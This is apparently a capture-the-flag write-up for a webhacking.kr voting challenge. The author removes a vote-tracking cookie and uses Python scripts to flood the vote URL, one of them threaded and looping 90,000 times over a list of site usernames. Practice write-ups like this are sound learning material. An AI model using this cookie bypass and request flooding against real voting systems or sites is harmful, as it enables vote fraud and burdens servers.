Given 
<img width="1402" height="846" alt="image" src="https://github.com/user-attachments/assets/41b87013-73b9-46b7-9aee-9879706fa926" />

* I looked at page source, nothing there.
* Checked for any hints in the website's context found uesr: admin1111

# Intuation
* When I pressed admin once, his score incresed by one
  <img width="550" height="66" alt="image" src="https://github.com/user-attachments/assets/3b438307-08c0-45a2-af87-0d0ad4b1c8a8" />

* when I pressed him again:
  <img width="550" height="66" alt="image" src="https://github.com/user-attachments/assets/8d3fa1d9-d8be-4ffc-a60d-9e840778bc38" />

## So my guess is that we must get admin1111 to 100/100 votes 


# NOTICE: 
* If we check the cookies on the first press we can see tat there is only PHPSESSID(not intresting), but when we press the second time
* we see:
  
  <img width="287" height="42" alt="image" src="https://github.com/user-attachments/assets/6fd107e7-eaaa-4155-ac55-9d51d5047452" />


* What Happens if we remove that cookie and 'vote' again? answer:
<img width="995" height="254" alt="image" src="https://github.com/user-attachments/assets/fbfc5747-36ca-4b5a-8cfd-0db872869a61" />


# SOLUTION OPTIONS:
### 1) We can vote manualy - repeat process 96 times(admin starts with 4 votes) 
### 2) We automate the process 

# Clearly we choose the cooler way!(manualy!)

## 1) 
<img width="1047" height="634" alt="image" src="https://github.com/user-attachments/assets/1647890a-38fb-482e-aea1-dc04c2e44613" />
when we vote the url is: https://webhacking.kr/challenge/code-5/?hit=<user>

## 2) 
send a request to that url, and send without the vote cookie, only the PHPSEESID(to identify us as a valid webhacking.kr user)

```python
import requests

def sendRequest():
    
    myC = {
        'PHPSESSID' : '<your cookie>' 
    }
    response = requests.get('https://webhacking.kr/challenge/code-5/?hit=admin1111', cookies=myC)

    #print(response.text)
    
    

def main():
    for _ in range(91):
        sendRequest()
    
    
if __name__ == '__main__':
    main()
```

the code takes time to execute... note that repeat the process 91 times, it depends on your needs

<img width="1392" height="875" alt="image" src="https://github.com/user-attachments/assets/a8337a72-c4b0-41f3-aa54-3e073dfdc5ec" />


we got admin to the top but notihng happened, maybe need to get everyone to 100\100 score 


repeat process for all

Updated code:

```python
import requests
from concurrent.futures import ThreadPoolExecutor

def sendRequest(username):
    
    myC = {
        'PHPSESSID' : '<your cookie>' 
    }
    
    url = 'https://webhacking.kr/challenge/code-5/?hit=' + username
    response = requests.get(url, cookies=myC)

    
    

def main():
    usernames = [
    "LuckyisLucky",
    "JotazHunter",
    "sh1220",
    "lila4828",
    "yyw1675",
    "F0F_w3",
    "zxcv86",
    "jiy2745",
    "UAIN?",
    "flow12",
    "implementmo",
    "stormsky2",
    "chani2004",
    "nothing143",
    "qq1593",
    "izumi_hyun",
    "qhott13",
    "xtoolx",
    "sarjgh",
    "plmokn123",
    "sejung06",
    "qudfhr34",
    "CATlover",
    "aaa1234aa",
    "nextherra",
    "kingluminance",
    "SANDAIA",
    "tjrghks0216",
    "#Smile 777",
    "qwer123412!",
    "legendaryko",
    "yechan_11",
    "taeu1125",
    "hrlf",
    "afjawfiejawijf",
    "kkm9348",
    "jhkimtest",
    "sung000202",
    "whidal1234",
    "ojg1117",
    "5ummer",
    "RORO",
    "cutiesoju",
    "teey",
    "khanhngk",
    "koo04",
    "김주완",
    "kokomong135",
    "dawne",
    "geonhakim",
    "auma_1",
    "mmpsj",
    "babadee",
    "cookiemonster0921",
    "mnb1256",
    "velojc",
    "cyan104",
    "krampus06",
    "khk_7",
    "scince0228",
    "edk2384",
    "akkareel",
    "erwdmfq",
    "xavier_choi",
    "asdfg123456",
    "m1rinae",
    "simjaemin2",
    "0xglitchy",
    "hackerdream",
    "asdf#",
    "dngur515",
    "kjk110168",
    "woneal",
    "blackdove",
    "hbkjy",
    "userid1111",
    "balh",
    "tester7908",
    "wwoamx1284",
    "kimgd0407",
    "dcd124012",
    "mmjj91211",
    "piary222",
    "pehdfuf0603",
    "asdf11",
    "qwe4547",
    "testtest63",
    "test5141",
    "test3412",
    "est",
    "toto123",
    "dobu",
    "bomi0311",
    "dksudrm",
    "hyemi",
    "s25jin0207",
    "jiwon1300",
    "luke",
    "gookbap",
    "jigu",
    "rebugui",
    "imleebruce",
    "katack8313",
    "Leftypower",
    "pandaallen",
    "kjs4072",
    "liz0904",
    "kys8336",
    "syu02786",
    "nyoung",
    "itzko",
    "HYEXE",
    "jhsd0411",
    "mickey8033",
    "Wolf1212",
    "neontlqkf",
    "zxcjkl123",
    "americano1"
    ]
  for _ in range(90000):

      with ThreadPoolExecutor(max_workers=20) as executor:
          executor.map(sendRequest, usernames)
          
    
if __name__ == '__main__':
    main()
```

#### Code explanation: 
1) created the usernames arr
2) created a pool of requests
3) created 20 threads that take a request every time and send it to the server without waiting for a response
4) then that process we ran many more times ubtil evryone have 100\100

# REALIZATION 
* My username is in the list, so im going to the old script and just maxing my own votes Wolf1212 -> 100\100



<img width="414" height="123" alt="image" src="https://github.com/user-attachments/assets/811c6413-cdbd-4c3d-8765-0cb74f13f1e8" />






